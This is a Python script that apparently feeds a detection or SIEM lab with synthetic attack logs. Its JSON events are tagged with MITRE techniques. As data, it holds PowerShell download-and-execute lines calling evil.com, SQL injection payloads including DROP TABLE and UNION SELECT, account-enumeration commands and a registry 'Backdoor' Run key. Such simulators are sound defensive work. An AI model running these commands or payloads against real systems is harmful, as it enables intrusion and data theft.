#!/usr/bin/env python3

import json
import time
import random
import logging
from datetime import datetime, timezone
from faker import Faker

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(name)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger("AttackSimulator")

fake = Faker()


class AttackSimulator:
    def __init__(self):
        self.log_file = "/app/logs/security_events.json"
        self.attacker_ips = [fake.ipv4_private() for _ in range(10)]
        self.victim_ips = [fake.ipv4_private() for _ in range(5)]
        self.users = [
            "admin",
            "john.doe",
            "jane.smith",
            "guest",
            "sa",
            "administrator",
            "root",
        ]

    def write_event(self, event):
        event["timestamp"] = datetime.now(timezone.utc).replace(tzinfo=None).isoformat() + 'Z'
        try:
            with open(self.log_file, "a") as f:
                f.write(json.dumps(event) + "\n")
        except Exception as e:
            logger.error(f"Error writing event: {e}")

    def simulate_brute_force(self):
        logger.info("🔴 Simulating Brute Force Attack (T1110.001)")

        attacker_ip = random.choice(self.attacker_ips)
        target_ip = random.choice(self.victim_ips)

        for i in range(random.randint(6, 15)):
            event = {
                "event_type": "authentication",
                "event_action": "failed_login",
                "source_ip": attacker_ip,
                "destination_ip": target_ip,
                "username": random.choice(["admin", "root", "administrator"]),
                "protocol": "ssh",
                "port": 22,
                "user_agent": "OpenSSH_8.2",
                "status": "failed",
                "reason": "invalid_password",
            }
            self.write_event(event)
            time.sleep(random.uniform(0.5, 2))

    def simulate_default_account_login(self):
        logger.info("🔴 Simulating Default Account login (T1078.001)")

        event = {
            "event_type": "authentication",
            "event_action": "successful_login",
            "source_ip": random.choice(self.attacker_ips),
            "destination_ip": random.choice(self.victim_ips),
            "username": random.choice(["admin", "administrator", "root", "guest"]),
            "protocol": "rdp",
            "port": 3389,
            "session_id": fake.uuid4(),
            "status": "success",
        }
        self.write_event(event)

    def simulate_powershell_execution(self):
        logger.info("🔴 Simulating Malicious PowerShell Execution (T1059.001)")

        malicious_commands = [
            "powershell.exe -encodedcommand JABZAG=AbgBlAHcALQBPAGIAagBlAGMAdAA=",
            "powershell.exe -enc QwBvAG4AdgBlAHIAdABGAHIAbwBtAC0ASgBzAG8AbgA=",
            'powershell.exe IEX (New-Object Net.WebClient).DownloadString("http://evil.com/payload.ps1")',
            "powershell.exe -w hidden -nop invoke-expression",
            "powershell.exe iex (iwr http://evil.com/script.ps1)",
        ]

        event = {
            "event_type": "process_creation",
            "process_name": "powershell.exe",
            "command_line": random.choice(malicious_commands),
            "parent_process": "cmd.exe",
            "user": random.choice(self.users),
            "source_ip": random.choice(self.victim_ips),
            "process_id": random.randint(1000, 9999),
            "integrity_level": "high",
        }
        self.write_event(event)

    def simulate_rdp_lateral_movement(self):
        logger.info("🔴 Simulating RDP Lateral Movement (T1021.001)")

        source_ip = random.choice(self.victim_ips)

        for i in range(random.randint(4, 8)):
            event = {
                "event_type": "network_connection",
                "protocol": "tcp",
                "source_ip": source_ip,
                "destination_ip": random.choice(self.victim_ips),
                "destination_port": 3389,
                "source_port": random.randint(49152, 65535),
                "bytes_sent": random.randint(1000, 5000),
                "bytes_received": random.randint(1000, 5000),
                "connection_state": "established",
            }
            self.write_event(event)
            time.sleep(random.uniform(1, 3))

    def simulate_mass_file_deletion(self):
        logger.info("🔴 Simulating Mass File Deletion (T1070.004)")

        user = random.choice(self.users)

        for i in range(random.randint(12, 20)):
            event = {
                "event_type": "file_operation",
                "operation": "delete",
                "file_path": f"C:\\Users\\{user}\\Documents\\{fake.file_name()}",
                "user": user,
                "source_ip": random.choice(self.victim_ips),
                "process_name": "explorer.exe",
                "success": True,
            }
            self.write_event(event)
            time.sleep(random.uniform(0.1, 0.5))

    def simulate_sql_injection(self):
        logger.info("🔴 Simulating SQL Injection Attack (T1190)")

        sql_payloads = [
            "' OR '1'='1",
            "'; DROP TABLE users--",
            "' UNION SELECT null, username, password FROM users--",
            "admin'--",
            "1' OR '1'='1' /*",
        ]

        event = {
            "event_type": "web_request",
            "method": "POST",
            "request_uri": f"/login.php?id={random.choice(sql_payloads)}",
            "source_ip": random.choice(self.attacker_ips),
            "destination_ip": random.choice(self.victim_ips),
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "status_code": 500,
            "response_size": random.randint(200, 1000),
        }
        self.write_event(event)

    def simulate_account_enumeration(self):
        logger.info("🔴 Simulating Account Enumeration (T1087.001)")

        enumeration_commands = [
            "net user",
            "net localgroup administrators",
            "whoami /all",
            "query user",
            "net user /domain",
        ]

        event = {
            "event_type": "process_creation",
            "process_name": "net.exe",
            "command_line": random.choice(enumeration_commands),
            "parent_process": "cmd.exe",
            "user": random.choice(self.users),
            "source_ip": random.choice(self.victim_ips),
            "process_id": random.randint(1000, 9999),
        }
        self.write_event(event)

    def simulate_lsass_access(self):
        logger.info("🔴 Simulating LSASS Memory Access (T1003.001)")

        event = {
            "event_type": "process_access",
            "source_process": "mimikatz.exe",
            "target_process": "lsass.exe",
            "access_type": "read_memory",
            "granted_access": "0x1010",
            "user": random.choice(self.users),
            "source_ip": random.choice(self.victim_ips),
            "success": True,
        }
        self.write_event(event)

    def simulate_c2_communication(self):
        logger.info("🔴 Simulating C2 Communication (T1071.001)")

        source_ip = random.choice(self.victim_ips)

        for i in range(random.randint(6, 10)):
            event = {
                "event_type": "network_connection",
                "protocol": "tcp",
                "source_ip": source_ip,
                "destination_ip": fake.ipv4_public(),
                "destination_port": random.choice([80, 443, 8080]),
                "source_port": random.randint(49152, 65535),
                "bytes_sent": random.randint(1000000, 5000000),
                "bytes_received": random.randint(1000, 10000),
                "connection_state": "established",
                "domain": fake.domain_name(),
            }
            self.write_event(event)
            time.sleep(random.uniform(2, 5))

    def simulate_registry_persistence(self):
        logger.info("🔴 Simulating Registry Persistence (T1547.001)")

        event = {
            "event_type": "registry_modification",
            "operation": "set_value",
            "registry_path": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Backdoor",
            "value_name": "Backdoor",
            "value_data": "C:\\Windows\\Temp\\malware.exe",
            "user": random.choice(self.users),
            "process_name": "reg.exe",
            "source_ip": random.choice(self.victim_ips),
        }
        self.write_event(event)

    def simulate_benign_traffic(self):
        event = {
            "event_type": "authentication",
            "event_action": "successful_login",
            "source_ip": random.choice(self.victim_ips),
            "destination_ip": random.choice(self.victim_ips),
            "username": "john.doe",
            "protocol": "kerberos",
            "status": "success",
        }
        self.write_event(event)

        event = {
            "event_type": "web_request",
            "method": "GET",
            "request_uri": "/index.html",
            "source_ip": random.choice(self.victim_ips),
            "destination_ip": random.choice(self.victim_ips),
            "status_code": 200,
            "user_agent": "Mozilla/5.0",
        }
        self.write_event(event)

    def run(self):
        logger.info("=" * 60)
        logger.info("Attack Simulator Started")
        logger.info("Generating simulated attack traffic...")
        logger.info("=" * 60 + "\n")

        attack_scenarios = [
            self.simulate_brute_force,
            self.simulate_default_account_login,
            self.simulate_powershell_execution,
            self.simulate_rdp_lateral_movement,
            self.simulate_mass_file_deletion,
            self.simulate_sql_injection,
            self.simulate_account_enumeration,
            self.simulate_lsass_access,
            self.simulate_c2_communication,
            self.simulate_registry_persistence,
        ]

        while True:
            try:
                if random.random() < 0.7:
                    attack = random.choice(attack_scenarios)
                    attack()
                else:
                    for _ in range(random.randint(1, 3)):
                        self.simulate_benign_traffic()

                sleep_time = random.randint(10, 30)
                logger.info(
                    f"⏳ Waiting {sleep_time} seconds before next simulation...\n"
                )
                time.sleep((sleep_time))

            except KeyboardInterrupt:
                logger.info("\nShutting down attack simulator...")
                break
            except Exception as e:
                logger.error(f"Error in simulation: {e}")
                time.sleep(10)


if __name__ == "__main__":
    simulator = AttackSimulator()
    simulator.run()
